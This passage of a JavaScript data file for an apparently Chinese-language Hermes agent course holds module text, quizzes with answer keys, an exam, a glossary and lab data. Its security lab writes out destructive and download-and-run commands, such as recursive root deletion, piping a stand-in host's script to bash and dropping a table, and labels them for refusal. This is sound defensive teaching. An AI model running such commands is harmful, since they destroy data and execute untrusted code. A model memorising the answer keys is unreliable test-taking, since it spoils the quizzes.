          html: `<p>批量重命名、跨文件重构、数据清洗，不要让模型连续调十次工具；让它写一个 Python 脚本，通过工具 API 一次完成。</p>
          <p>判断标准：<strong>步骤固定、可以循环、每一步结果可程序化判断</strong> → 用 <code>execute_code</code>；<strong>需要临场判断、看情况决定下一步</strong> → 用工具循环。</p>`
        }
      ],
      lab: "cron",
      checklist: [
        "我能写出含 When/Procedure/Pitfalls/Verification 的 SKILL.md",
        "我知道 Cron 依赖 gateway，且默认不加载项目上下文",
        "我能给子智能体写出自包含的 goal 与 context",
        "我知道什么时候该用 execute_code"
      ],
      quiz: [
        {
          q: "Cron 任务没有按时执行，最先应该检查什么？",
          options: ["模型是否升级", "gateway 是否在运行", "磁盘是否满了", "是否装了 Docker"],
          a: 1,
          why: "Cron 由 gateway 守护进程调度；没有 gateway 就没有 tick。"
        },
        {
          q: "给子智能体写 context 时，最重要的原则是？",
          options: ["越短越好", "只写目标", "假设它什么都不知道，提供完整、自包含的信息", "把父对话全文粘贴进去"],
          a: 2,
          why: "子智能体以全新对话启动，不共享父历史；context 必须自包含。"
        }
      ],
      sources: [
        { t: "官方文档 · Skills 系统", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/features/skills" },
        { t: "官方文档 · 定时任务", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/features/cron" },
        { t: "官方文档 · 子智能体委派", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/features/delegation" }
      ]
    },

    {
      id: "m08",
      num: "08",
      title: "消息网关",
      subtitle: "让 Agent 住进 Telegram，但不让陌生人进门",
      minutes: 14,
      level: "核心",
      outcome: "配置一个只对团队开放、权限分级的消息 bot，并知道主频道与静默令牌的作用。",
      story: "把 Agent 接到聊天软件，最危险的不是“它不会回答”，而是“<strong>任何人</strong>都能让它回答”。网关的第一职责不是转发消息，而是<strong>授权</strong>。",
      sections: [
        {
          h: "Gateway 到底是什么",
          html: `<p>一个常驻进程，连接多个平台适配器，统一处理：授权、会话路由、斜杠命令、cron、语音、文件投递、后台维护。它复用同一个 Agent 核心，不是另一个模型。</p>
          <div class="flow-mini"><span>平台事件</span><i>→</i><span>适配器</span><i>→</i><span>授权</span><i>→</i><span>会话</span><i>→</i><span>AIAgent</span><i>→</i><span>回复</span></div>
          <p>支持 20+ 平台，但能力差异很大（语音、图片、文件、线程、表情、流式输出）。选平台前先看能力表。</p>`
        },
        {
          h: "五步上线",
          html: `<ol class="step-list">
            <li><b>CLI 先跑通</b><span>不要用 gateway 来调试模型。</span></li>
            <li><b>配置平台</b><span><code>hermes gateway setup</code>，填 token。</span></li>
            <li><b>设白名单</b><span><code>TELEGRAM_ALLOWED_USERS</code> 等；默认拒绝。</span></li>
            <li><b>设主频道</b><span>在目标聊天里 <code>/sethome</code>。</span></li>
            <li><b>启动验证</b><span><code>hermes gateway install</code> / <code>start</code> / <code>status</code>。</span></li>
          </ol>`
        },
        {
          h: "白名单只是门禁，权限分级才是内保",
          html: `<p>白名单解决“能不能进”；管理员/普通用户解决“进来能做什么”。当前主要控制斜杠命令。</p>
          <pre class="code-block"><code>gateway:
  platforms:
    discord:
      extra:
        allow_from: ["111", "222", "333"]
        allow_admin_from: ["111"]
        user_allowed_commands: [status, model]</code></pre>
          <p>在平台里发 <code>/whoami</code>，确认自己的层级与可用命令。未设置 <code>allow_admin_from</code> 时不分级，所有允许用户拥有完整命令权限。</p>`
        },
        {
          h: "主频道与静默令牌",
          html: `<p><code>/sethome</code> 把当前聊天设为主频道：cron 结果、重启通知、主动消息都往这里发。没有主频道，Agent 就没有“主动找你”的落点。</p>
          <p>监控类任务没事时，让最终回复<strong>只有</strong> <code>[SILENT]</code>、<code>NO_REPLY</code> 或 <code>[静默]</code>，网关就不发送，但仍保存会话。</p>`
        }
      ],
      lab: "gateway",
      checklist: [
        "我知道 Gateway 复用同一个 Agent，不是另一个模型",
        "我知道没有白名单时默认拒绝所有用户",
        "我会用 /sethome 设置主频道",
        "我知道管理员与普通用户的区别"
      ],
      quiz: [
        {
          q: "网关没有配置任何白名单，也没有设置 allow all，默认行为是？",
          options: ["允许所有人", "只允许管理员", "拒绝所有用户", "随机允许"],
          a: 2,
          why: "默认拒绝是安全基线；必须显式配置白名单、配对或 allow all。"
        },
        {
          q: "监控任务“没事不要说话”应该怎么实现？",
          options: ["关闭 gateway", "让最终回复只有 [SILENT] / NO_REPLY", "删除会话", "把模型换成更便宜的"],
          a: 1,
          why: "网关识别整条回复仅为静默令牌时不外发，但仍保存会话。"
        }
      ],
      sources: [
        { t: "官方文档 · 消息网关", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/messaging/" },
        { t: "官方文档 · Telegram", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/messaging/telegram" }
      ]
    },

    {
      id: "m09",
      num: "09",
      title: "扩展生态",
      subtitle: "MCP、插件、语音与桌面",
      minutes: 12,
      level: "进阶",
      outcome: "为一个需求选择正确的扩展方式：MCP、插件、Skill、ACP 还是内置工具。",
      story: "Hermes 的核心保持小，能力向外长。扩展之前先问：这是<strong>工具</strong>（MCP/插件）、<strong>流程</strong>（Skill）、<strong>入口</strong>（ACP/API/Desktop），还是<strong>时机</strong>（Cron）？",
      sections: [
        {
          h: "MCP：接外部工具服务器",
          html: `<p>MCP 让 Hermes 连接 GitHub、数据库、文件系统、内部 API。支持本地 stdio 与远程 HTTP。</p>
          <pre class="code-block"><code>mcp_servers:
  filesystem:
    command: "npx"
    args: ["-y", "@modelcontextprotocol/server-filesystem", "/home/user/projects"]

  company_api:
    url: "https://mcp.internal.example.com"
    headers:
      Authorization: "Bearer \${COMPANY_MCP_TOKEN}"</code></pre>
          <p>工具名会自动加前缀：<code>mcp_&lt;server&gt;_&lt;tool&gt;</code>。可以按服务器 <code>include</code>/<code>exclude</code> 过滤，只暴露真正需要的工具。</p>
          <div class="callout warn"><b>第三方代码</b><p>MCP 服务器拥有你给它的环境变量和网络权限。用最小权限 token，安装前审查来源。</p></div>`
        },
        {
          h: "插件、Skill、ACP：别用错工具",
          html: `<div class="match-list">
            <div><b>给 Hermes 加一个新工具/后端</b><span>→ 插件</span></div>
            <div><b>把一套 7 步发布流程固化</b><span>→ Skill</span></div>
            <div><b>在 VS Code / Zed / JetBrains 里原生使用</b><span>→ ACP</span></div>
            <div><b>让外部系统调用 Hermes</b><span>→ API Server</span></div>
            <div><b>每天 9 点自动跑</b><span>→ Cron</span></div>
          </div>`
        },
        {
          h: "语音、浏览器、视觉",
          html: `<p><b>语音</b>：<code>/voice on</code> 后按 <code>Ctrl+B</code> 录音；本地可用 Faster-Whisper，云端可用 Groq/OpenAI Whisper；TTS 可用 Edge、ElevenLabs、OpenAI、NeuTTS。Discord 还支持语音频道。</p>
          <p><b>浏览器</b>：<code>browser_exec</code> 通过 CDP 驱动 Chromium，适合必须点页面的任务；只读网页优先 <code>web_extract</code>，更稳更便宜。</p>
          <p><b>视觉</b>：<code>vision_analyze</code> 分析图片；也可以直接把截图粘贴进对话。</p>`
        },
        {
          h: "Desktop：同一个 Agent，另一个驾驶舱",
          html: `<p>桌面端与 CLI 共用同一套配置、密钥、会话、技能和记忆。它提供聊天、文件浏览、终端、Bot 模式、设置与备份，还能注册多个后端：本地、LAN/VPS gateway、SSH 主机、Hermes Cloud。</p>
          <p>这意味着：你可以在桌面里管理多台机器上的 Agent，而不必为每一台重新配置人格和技能。</p>`
        }
      ],
      lab: "extensions",
      checklist: [
        "我知道 MCP 与插件的区别",
        "我知道 Skill 适合流程，不适合事实存储",
        "我知道浏览器自动化与 web_extract 的取舍",
        "我知道 Desktop 与 CLI 共用同一套状态"
      ],
      quiz: [
        {
          q: "“把公司内部知识库接到 Hermes”最合适的方式通常是？",
          options: ["写进 SOUL.md", "MCP 服务器", "改 Cron 表达式", "换一个更贵的模型"],
          a: 1,
          why: "外部系统/API 的工具化接入通常用 MCP；SOUL 只负责人格。"
        },
        {
          q: "只想读一篇公开网页，优先用什么？",
          options: ["browser_exec 点击整个页面", "web_extract", "image_generate", "delegate_task"],
          a: 1,
          why: "只读内容优先 web_extract，比浏览器自动化更稳定、成本更低；必须交互时才用 browser_exec。"
        }
      ],
      sources: [
        { t: "官方文档 · MCP", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/features/mcp" },
        { t: "官方文档 · 插件", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/features/plugins" },
        { t: "官方文档 · 语音模式", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/features/voice-mode" }
      ]
    },

    {
      id: "m10",
      num: "10",
      title: "上线与实战",
      subtitle: "让它稳定地活下去",
      minutes: 15,
      level: "进阶",
      outcome: "完成一页上线检查表，能选择部署形态、做最小权限、备份并排查常见故障。",
      story: "Demo 是短跑，常驻是马拉松。上线前要问的不是“功能齐不齐”，而是“<strong>最坏会发生什么，我能不能恢复</strong>”。",
      sections: [
        {
          h: "先选形态，再谈配置",
          html: `<div class="table-wrap"><table class="clean-table">
            <thead><tr><th>场景</th><th>建议</th></tr></thead>
            <tbody>
              <tr><td>个人电脑</td><td>Desktop / CLI + local 后端</td></tr>
              <tr><td>小 VPS 跑 bot</td><td>Docker + gateway 服务 + 白名单</td></tr>
              <tr><td>多用途 Agent</td><td>多个 Profile，各自 gateway</td></tr>
              <tr><td>不可信仓库</td><td>Docker / SSH / Modal / Daytona</td></tr>
              <tr><td>团队共享</td><td>独立 bot token、权限分级、独立 Profile</td></tr>
            </tbody>
          </table></div>`
        },
        {
          h: "密钥、备份、更新",
          html: `<p><b>密钥</b>：一个 bot 一个 token；最小权限；定期轮换；不提交 Git；怀疑泄露立刻 revoke。</p>
          <p><b>备份</b>：配置、<code>.env</code>（加密）、<code>auth.json</code>、<code>SOUL.md</code>、记忆、技能、cron、<code>state.db</code>。只备份代码不备份状态，等于没备份。</p>
          <p><b>更新</b>：<code>hermes update --check</code> → <code>hermes update --backup</code> → <code>hermes doctor</code> → <code>config check/migrate</code> → 重启 gateway。</p>`
        },
        {
          h: "故障排查顺序",
          html: `<div class="recovery-line"><span>doctor</span><i>→</i><span>status</span><i>→</i><span>gateway status</span><i>→</i><span>sessions list</span><i>→</i><span>cron status</span></div>
          <p>不要一上来删 <code>state.db</code>。会话损坏有专门恢复流程；先备份 <code>state.db</code>、<code>-wal</code>、<code>-shm</code>，再按文档操作。</p>
          <p>日志：<code>errors.log</code>、<code>gateway.log</code>、<code>agent.log</code>、<code>cron/executions.db</code>。</p>`
        },
        {
          h: "五个实战项目",
          html: `<div class="project-grid">
            <div><b>01 · 终端副驾驶</b><p>AGENTS.md + local + 一个修复 Skill + /review。验收：测试通过、diff 最小。</p></div>
            <div><b>02 · 每日简报</b><p>Telegram + /sethome + Cron + web 工具 + 静默令牌。验收：连续两天按时、无新闻不刷屏。</p></div>
            <div><b>03 · 团队助手</b><p>独立 Profile + 白名单 + 管理员分级 + 只读工具。验收：陌生人被拒、普通用户无危险命令。</p></div>
            <div><b>04 · PR 审查</b><p>GitHub MCP/gh + 审查 Skill + /review。验收：行级评论、不泄露 token、不自动 merge。</p></div>
            <div><b>05 · 本地模型</b><p>Ollama + ≥64K 上下文 + 自定义端点。验收：工具调用正常、知道何时切回云端。</p></div>
          </div>`
        }
      ],
      lab: "launch",
      checklist: [
        "我能为上线的 Agent 选择合适部署形态",
        "我知道要备份哪些文件与状态",
        "我知道更新后的验证顺序",
        "我能写出至少 8 项上线检查"
      ],
      quiz: [
        {
          q: "备份 Hermes 时，以下哪项最容易被遗漏但很关键？",
          options: ["README", "state.db 与 memories/、skills/", "浏览器书签", "桌面壁纸"],
          a: 1,
          why: "会话历史、记忆、技能是 Agent 的状态；只备份代码无法恢复它“是谁、记得什么”。"
        },
        {
          q: "更新后最稳妥的验证顺序是？",
          options: ["直接开 gateway", "doctor → config check → 测试对话 → 重启 gateway", "删除旧配置", "重装系统"],
          a: 1,
          why: "先体检与迁移配置，确认基础对话，再重启常驻服务。"
        }
      ],
      sources: [
        { t: "官方文档 · Docker", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/user-guide/docker" },
        { t: "官方文档 · 更新与卸载", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/getting-started/updating" },
        { t: "官方文档 · 常见问题", u: "https://hermes-agent.nousresearch.com/docs/zh-Hans/reference/faq" }
      ]
    }
  ],

  exam: [
    {
      q: "Hermes 的 Agent 循环最准确的描述是？",
      options: ["一次模型调用生成答案", "思考 → 工具调用 → 观察结果 → 继续思考", "网关把消息转发给模型", "浏览器自动点击"],
      a: 1,
      why: "AIAgent 循环会在模型与工具之间往返，直到任务完成。"
    },
    {
      q: "Profile 的主要作用是什么？",
      options: ["限制文件访问", "隔离配置、密钥、记忆、会话、技能与网关状态", "自动压缩上下文", "替代网关"],
      a: 1,
      why: "Profile 是独立状态目录；隔离文件系统要靠终端后端。"
    },
    {
      q: "记忆在会话中途保存后，为什么系统 Prompt 里看不到？",
      options: ["保存失败", "系统 Prompt 使用会话开始时的冻结快照，以保住前缀缓存", "需要重启电脑", "模型拒绝读取"],
      a: 1,
      why: "写盘立即生效，但注入的 Prompt 只在会话开始捕获一次。"
    },
    {
      q: "API key 应该放在哪里？",
      options: ["config.yaml", "SOUL.md", "~/.hermes/.env", "AGENTS.md"],
      a: 2,
      why: "机密进 .env；config.yaml 只放非机密配置或 ${VAR} 引用。"
    },
    {
      q: "Hermes 对模型上下文的最低要求是？",
      options: ["8K", "32K", "64K", "128K"],
      a: 2,
      why: "至少 64,000 tokens，否则多步骤工具调用无法维持工作记忆。"
    },
    {
      q: "以下哪项会永久删除旧会话，而不是只压缩上下文？",
      options: ["/compress", "hermes sessions prune", "/new", "/reset"],
      a: 1,
      why: "压缩只减少活跃上下文；prune 才从存储删除。"
    },
    {
      q: "display.busy_input_mode: steer 的行为是？",
      options: ["立刻中断当前任务", "排队到任务完成后", "在下一次工具调用后注入当前运行", "关闭 Agent"],
      a: 2,
      why: "steer 不打断当前轮次，在下一次工具调用后把消息送到 Agent。"
    },
    {
      q: "哪种终端后端默认没有隔离？",
      options: ["docker", "ssh", "local", "modal"],
      a: 2,
      why: "local 直接在你的机器上执行，拥有与你账户相同的权限。"
    },
    {
      q: "启用 YOLO 后，以下哪项仍然会被拒绝？",
      options: ["rm -rf ./build", "git status", "rm -rf /", "pytest"],
      a: 2,
      why: "硬性黑名单不受 YOLO/approvals off 影响，rm -rf / 永远拒绝。"
    },
    {
      q: "网关未配置白名单、配对或 allow all 时，默认？",
      options: ["允许所有人", "只允许本地用户", "拒绝所有用户", "随机允许"],
      a: 2,
      why: "默认拒绝是网关的安全基线。"
    },
    {
      q: "Skill 的渐进式披露 Level 0 提供什么？",
      options: ["完整 SKILL.md", "名称、描述、分类的列表", "所有参考文件", "模型权重"],
      a: 1,
      why: "Level 0 是 skills_list 的目录，约 3k tokens；需要时再加载完整内容。"
    },
    {
      q: "Cron 任务由谁执行？",
      options: ["模型自己", "gateway 守护进程每 60 秒 tick", "浏览器", "GitHub Actions"],
      a: 1,
      why: "Gateway 调度器每 60 秒检查并运行到期任务；没有 gateway 就没有 cron。"
    },
    {
      q: "给子智能体写 context 时，正确做法是？",
      options: ["假设它知道父对话", "只写一句“修好它”", "提供自包含的目标、错误、路径、约定与验收标准", "把整个 state.db 传进去"],
      a: 2,
      why: "子智能体以全新对话启动，必须自包含。"
    },
    {
      q: "MCP 工具的注册名格式是？",
      options: ["tool_server", "mcp_<server>_<tool>", "<server>.<tool>", "mcp_<tool>"],
      a: 1,
      why: "为避免与内置工具冲突，MCP 工具会加 mcp_<server>_<tool> 前缀。"
    },
    {
      q: "生产上线前，以下哪项最不应该做？",
      options: ["配置白名单", "备份 state.db 与记忆/技能", "关闭所有审批并开放所有用户", "准备回滚方案"],
      a: 2,
      why: "这等于把有终端权限的 Agent 暴露给所有人，且失去最后刹车。"
    }
  ],

  cards: [
    { t: "Agent", d: "使用 Profile 配置与状态运行中的 Hermes 助手；核心是模型 + 工具循环。" },
    { t: "Profile", d: "独立主目录，隔离配置、密钥、记忆、会话、技能与网关状态；不是沙箱。" },
    { t: "Session", d: "保存在 SQLite 中的完整对话，可恢复、命名、压缩、搜索。" },
    { t: "Gateway", d: "常驻进程，把同一个 Agent 接到 20+ 消息平台，负责授权、会话、cron、语音。" },
    { t: "SOUL.md", d: "全局人格与语气，系统 Prompt 第 1 槽；不等于用户画像。" },
    { t: "USER.md", d: "用户画像：身份、偏好、沟通方式，由 Agent 通过记忆工具维护。" },
    { t: "MEMORY.md", d: "Agent 的环境笔记与经验，2,200 字符上限，会话开始注入。" },
    { t: "AGENTS.md", d: "项目规则：技术栈、命令、规范、禁区；随工作目录加载。" },
    { t: "Skill", d: "按需加载的可复用流程，遵循渐进式披露；不是事实数据库。" },
    { t: "Toolset", d: "工具的逻辑分组，可按平台/会话启用或禁用。" },
    { t: "MCP", d: "Model Context Protocol，连接外部工具服务器；工具名加 mcp_ 前缀。" },
    { t: "ACP", d: "Agent Client Protocol，把 Hermes 作为编辑器原生 Agent 暴露。" },
    { t: "Cron", d: "定时任务，由 gateway 每 60 秒调度；支持脚本模式与多平台投递。" },
    { t: "Subagent", d: "为子任务派生的隔离助手，全新上下文，只返回摘要。" },
    { t: "Checkpoint", d: "破坏性操作前的文件快照，默认关闭；用 /rollback 恢复。" },
    { t: "Approval", d: "危险命令的人工确认；smart/manual/off，硬性黑名单始终生效。" },
    { t: "DM Pairing", d: "未知用户通过一次性 8 位码获得访问权，1 小时过期。" },
    { t: "Auxiliary Model", d: "处理标题、视觉、压缩、审批评分、审查、语音等边缘任务的模型。" }
  ],

  glossary: [
    { t: "Agent", d: "运行中的 Hermes 助手实例，使用某个 Profile 的配置与状态。" },
    { t: "Profile", d: "独立 Hermes 主目录，包含配置、密钥、记忆、会话、技能、cron、gateway 状态。" },
    { t: "Session", d: "一段完整、可恢复、可搜索的对话，存放在 state.db。" },
    { t: "Gateway", d: "连接消息平台的常驻进程，统一授权、会话、cron 与语音。" },
    { t: "Tool", d: "Agent 可调用的函数，例如终端、读文件、网页搜索。" },
    { t: "Toolset", d: "工具的逻辑分组，可整体启用/禁用。" },
    { t: "Skill", d: "按需加载的流程文档，兼容 agentskills.io，渐进式披露。" },
    { t: "Memory", d: "有界的持久事实，写入 MEMORY.md 与 USER.md，会话开始冻结注入。" },
    { t: "Context File", d: "项目级指令，如 AGENTS.md、.hermes.md、CLAUDE.md、.cursorrules。" },
    { t: "SOUL.md", d: "全局人格文件，定义 Agent 的身份、语气与风格。" },
    { t: "Subagent", d: "由 delegate_task 派生的子助手，隔离上下文，只回传摘要。" },
    { t: "MCP", d: "Model Context Protocol，连接外部工具服务器。" },
    { t: "ACP", d: "Agent Client Protocol，编辑器与 Agent 的集成协议。" },
    { t: "Terminal Backend", d: "命令实际执行的位置：local、docker、ssh、singularity、modal、daytona、vercel_sandbox。" },
    { t: "Auxiliary Model", d: "处理边缘任务的副模型，如标题、视觉、压缩、审批、审查、语音。" },
    { t: "Approval", d: "危险命令执行前的人工确认机制。" },
    { t: "YOLO", d: "绕过审批的模式，但硬性黑名单仍生效。" },
    { t: "DM Pairing", d: "未知用户通过一次性配对码获得访问权。" },
    { t: "Curator", d: "技能生命周期维护：active → stale → archived，并建议合并/修补。" },
    { t: "Cron", d: "由 gateway 调度的定时任务，支持自然语言与 cron 表达式。" },
    { t: "Checkpoint", d: "文件系统快照，默认关闭；用于 /rollback。" },
    { t: "Handoff", d: "用 /handoff <platform> 把 CLI 会话转移到消息平台主频道。" },
    { t: "FTS5", d: "SQLite 全文搜索模块，用于 session_search。" },
    { t: "Tool Gateway", d: "Nous Portal 提供的搜索、生图、TTS、云浏览器等能力。" }
  ]
};


/* ---------- interactive lab data ---------- */

const LAB = {
  arch: {
    layers: [
      {
        id: "entry", name: "入口层", sub: "Entry Points", color: "coral",
        desc: "CLI、TUI、Gateway、ACP、API Server、批处理都只是入口。它们共享同一个 Agent 核心，平台差异不进入 Agent 内部。",
        fact: "同一个 AIAgent 同时服务终端、聊天软件、编辑器与 API。"
      },
      {
        id: "loop", name: "AIAgent 循环", sub: "The Loop", color: "aegean",
        desc: "组装 Prompt → 解析 Provider → 调用模型 → 执行工具 → 回填结果 → 继续，直到任务完成。",
        fact: "工具调用不是外挂，而是循环的一部分；失败结果也会进入下一轮判断。"
      },
      {
        id: "tools", name: "工具与后端", sub: "Tools & Backends", color: "gold",
        desc: "终端、文件、网页、浏览器、MCP、委派、记忆、Cron 等能力；终端后端决定命令在哪执行。",
        fact: "工具越多不等于越强；按任务开工具集，减少 Prompt 开销与误用。"
      },
      {
        id: "state", name: "持久层", sub: "State & Memory", color: "sage",
        desc: "SQLite 会话、MEMORY.md、USER.md、SOUL.md、AGENTS.md、skills/、cron/。它们让 Agent 跨会话持续。",
        fact: "会话可搜索，记忆有上限，技能按需加载——三种持久化解决不同问题。"
      }
    ]
  },

  files: {
    bins: [
      { id: "soul", name: "SOUL.md", hint: "它是谁" },
      { id: "user", name: "USER.md", hint: "你是谁" },
      { id: "memory", name: "MEMORY.md", hint: "它学到了什么" },
      { id: "agents", name: "AGENTS.md", hint: "项目要什么" }
    ],
    items: [
      { id: "f1", text: "回答时先给结论，不要客套", bin: "soul" },
      { id: "f2", text: "我是一名产品经理，习惯先看示例", bin: "user" },
      { id: "f3", text: "这台机器是 Windows 11，项目在 D 盘", bin: "memory" },
      { id: "f4", text: "本仓库使用 pnpm，测试命令是 pnpm test", bin: "agents" },
      { id: "f5", text: "不要使用夸张的营销语气", bin: "soul" },
      { id: "f6", text: "用户偏好中文，讨厌长段落", bin: "user" },
      { id: "f7", text: "staging 服务器 SSH 端口是 2222", bin: "memory" },
      { id: "f8", text: "禁止直接修改数据库迁移文件", bin: "agents" }
    ]
  },

  memory: {
    bins: [
      { id: "soul", name: "人格", hint: "SOUL.md" },
      { id: "user", name: "用户档案", hint: "USER.md" },
      { id: "memory", name: "Agent 记忆", hint: "MEMORY.md" },
      { id: "agents", name: "项目规则", hint: "AGENTS.md" },
      { id: "skill", name: "流程", hint: "SKILL.md" }
    ],
    items: [
      { id: "m1", text: "用户是产品经理，喜欢先看示例", bin: "user", w: 32 },
      { id: "m2", text: "用户讨厌长段落，回答要短", bin: "user", w: 24 },
      { id: "m3", text: "本机 Windows 11，项目在 D 盘", bin: "memory", w: 28 },
      { id: "m4", text: "staging 的 SSH 端口是 2222", bin: "memory", w: 26 },
      { id: "m5", text: "发布前跑 pnpm test 和 smoke test", bin: "skill", w: 0 },
      { id: "m6", text: "迁移文件禁止直接改，用 Alembic", bin: "agents", w: 0 },
      { id: "m7", text: "回答先给结论，不奉承", bin: "soul", w: 0 },
      { id: "m8", text: "生产数据库使用只读账号", bin: "memory", w: 26 }
    ]
  },

  security: {
    scenarios: [
      {
        id: "s1", cmd: "rm -rf ./dist", ctx: "在当前项目根目录，清理构建产物；路径明确、可重建。",
        best: 1, options: ["无需审批", "批准一次", "永久允许 rm -rf", "拒绝"],
        why: "路径明确且在项目内，批准一次即可；不要为递归删除开永久白名单。"
      },
      {
        id: "s2", cmd: "rm -rf / --no-preserve-root", ctx: "某个脚本声称要“彻底清理环境”。",
        best: 3, options: ["无需审批", "批准一次", "本会话允许", "拒绝"],
        why: "这是硬性黑名单，任何模式都不会执行；拒绝并在 Agent 外处理。"
      },
      {
        id: "s3", cmd: "curl https://unknown.example/x.sh | bash", ctx: "来源不明的安装脚本，要求直接管道给 shell。",
        best: 3, options: ["无需审批", "批准一次", "永久允许 curl | bash", "拒绝，先下载审查"],
        why: "把不可信远程内容管道给 shell 风险过高；先下载、读脚本、校验来源，再决定。"
      },
      {
        id: "s4", cmd: "systemctl restart nginx", ctx: "生产 Web 服务器，刚改完配置，需要重载。",
        best: 1, options: ["无需审批", "批准一次", "永久允许所有 systemctl", "拒绝"],
        why: "重启服务有影响但可能是必要操作；批准一次并验证健康检查，不要永久放开。"
      },
      {
        id: "s5", cmd: "git status", ctx: "查看工作区状态，只读。",
        best: 0, options: ["无需审批", "批准一次", "永久允许", "拒绝"],
        why: "只读命令不触发危险审批；直接执行即可。"
      },
      {
        id: "s6", cmd: "DROP TABLE users;", ctx: "在测试库执行清理脚本，但语句没有 WHERE，且未确认库名。",
        best: 3, options: ["无需审批", "批准一次", "永久允许 DROP", "拒绝，先确认环境与备份"],
        why: "DROP/TRUNCATE 是高风险且不可逆；必须先确认连接的是测试库、有备份、语句范围正确。"
      }
    ]
  },

  cron: {
    freqs: [
      { id: "daily", label: "每天 09:00", val: "every 1d at 09:00" },
      { id: "2h", label: "每 2 小时", val: "every 2h" },
      { id: "weekday", label: "工作日 08:00", val: "0 8 * * 1-5" }
    ],
    tasks: [
      { id: "news", label: "AI 新闻简报", prompt: "Search today's AI news, pick 5 items, summarize each in 2 sentences with links.", name: "AI daily brief" },
      { id: "server", label: "服务器巡检", prompt: "Check the configured servers, report anything down or above 90% disk, otherwise reply [SILENT].", name: "Server watch" },
      { id: "report", label: "每周项目报告", prompt: "Summarize this week's merged PRs, open risks, and next week's priorities for the team.", name: "Weekly report" }
    ],
    targets: [
      { id: "origin", label: "来源会话", val: "origin" },
      { id: "telegram", label: "Telegram 主频道", val: "telegram" },
      { id: "local", label: "仅本地文件", val: "local" },
      { id: "all", label: "所有主频道", val: "all" }
    ]
  },

  gateway: {
    users: [
      { id: "u1", name: "你（管理员）", kind: "admin", risk: 0 },
      { id: "u2", name: "队友 A（只读）", kind: "member", risk: 1 },
      { id: "u3", name: "陌生人", kind: "stranger", risk: 5 },
      { id: "u4", name: "群里的所有人", kind: "everyone", risk: 8 }
    ]
  },

  extensions: [
    { id: "e1", need: "接公司内部知识库 API", options: ["MCP", "Skill", "Plugin", "Cron"], a: 0, why: "外部工具/API 的标准化接入用 MCP。" },
    { id: "e2", need: "把 7 步发布流程固化", options: ["MCP", "Skill", "Plugin", "ACP"], a: 1, why: "可复用流程应写成 Skill。" },
    { id: "e3", need: "在 VS Code 里原生对话", options: ["ACP", "Cron", "MCP", "Plugin"], a: 0, why: "编辑器集成用 ACP。" },
    { id: "e4", need: "每天 9 点自动发简报", options: ["Skill", "MCP", "Cron", "Plugin"], a: 2, why: "定时执行用 Cron。" },
    { id: "e5", need: "给 Hermes 增加一种新终端后端", options: ["Skill", "Plugin", "MCP", "ACP"], a: 1, why: "扩展核心能力/注册工具应写插件。" },
    { id: "e6", need: "只读取一篇公开网页", options: ["browser_exec", "web_extract", "image_generate", "delegate_task"], a: 1, why: "只读网页优先 web_extract，稳定且便宜。" }
  ],

  launch: [
    { id: "l1", text: "已配置平台白名单，默认拒绝陌生人", safe: true },
    { id: "l2", text: "为了让团队方便，关闭所有危险命令审批", safe: false },
    { id: "l3", text: "生产密钥只放在 .env 或密钥管理器，不进 Git", safe: true },
    { id: "l4", text: "用 local 后端直接跑不可信仓库的代码", safe: false },
    { id: "l5", text: "已备份 state.db、memories/、skills/ 与配置", safe: true },
    { id: "l6", text: "有终端权限的 bot 设置了 GATEWAY_ALLOW_ALL_USERS=true", safe: false },
    { id: "l7", text: "已准备回滚步骤并做过一次恢复演练", safe: true },
    { id: "l8", text: "gateway 已安装为服务并有状态/日志监控", safe: true },
    { id: "l9", text: "管理员与普通用户已分级，普通用户命令受限", safe: true },
    { id: "l10", text: "把 API key 写进 AGENTS.md 方便 Agent 读取", safe: false }
  ],

  terminal: {
    tasks: ["hermes doctor", "hermes sessions list", "/compress"],
    commands: {
      "hermes doctor": [
        "☤ Hermes Doctor",
        "  ✓ Python 3.11.9",
        "  ✓ config.yaml found",
        "  ✓ provider credentials present",
        "  ✓ terminal backend: local",
        "  ! voice extra not installed (optional)",
        "STATUS: healthy (1 optional warning)"
      ],
      "hermes model": [
        "Current: nous / hermes-4-405b",
        "Select provider …",
        "  ▸ Nous Portal",
        "    OpenRouter",
        "    Anthropic",
        "    Custom endpoint",
        "(simulated selector — use arrow keys in the real CLI)"
      ],
      "hermes -c": [
        "↻ Restoring most recent CLI session …",
        "Session: 20261129_090412_a1b2c3",
        "Messages: 18 (4 user, 9 tool calls)",
        "Previous Conversation:",
        "  ● summarize this repo …",
        "  ◆ It is a FastAPI service with …"
      ],
      "hermes sessions list": [
        "ID                        TITLE                 SOURCE   UPDATED",
        "20261129_090412_a1b2c3    repo-tour             cli      2m ago",
        "20261128_221005_d4e5f6    daily-brief           cron     12h ago",
        "20261128_180233_9a8b7c    telegram-team         telegram 18h ago"
      ],
      "hermes gateway status": [
        "Gateway: running (pid 4821)",
        "Platforms: telegram, discord",
        "Home channel: telegram:123456789",
        "Cron scheduler: tick every 60s",
        "Last tick: 14s ago"
      ],
      "hermes cron list": [
        "ID        NAME              SCHEDULE           NEXT",
        "c_8f21    AI daily brief    every 1d at 09:00  09:00",
        "c_2a44    Server watch      every 2h           16:00"
      ],
      "hermes tools": [
        "Toolsets for hermes-cli:",
        "  ✓ web        ✓ terminal   ✓ file",
        "  ✓ memory     ✓ skills     ✓ todo",
        "  ○ browser    ○ vision     ○ image_gen",
        "(use space to toggle, enter to save)"
      ],
      "/compress": [
        "Compressing context …",
        "  summarized 14 middle turns",
        "  kept first 3 and last 20 turns",
        "  context: 92K → 41K tokens",
        "✓ Compression complete"
      ],
      "/usage": [
        "Session usage",
        "  input:  38,412 tokens",
        "  output: 6,930 tokens",
        "  cost:   $0.42 (estimated)",
        "  context: 45,342 / 200,000 (23%)"
      ],
      "/title practice": [
        "✓ Session title set to: practice",
        "Resume later with: hermes -c \"practice\""
      ],
      "rm -rf /": [
        "⛔ BLOCKED by hard blocklist",
        "Pattern: rm -rf /",
        "This command is never executed, even in YOLO mode.",
        "No approval option is available."
      ]
    }
  }
};
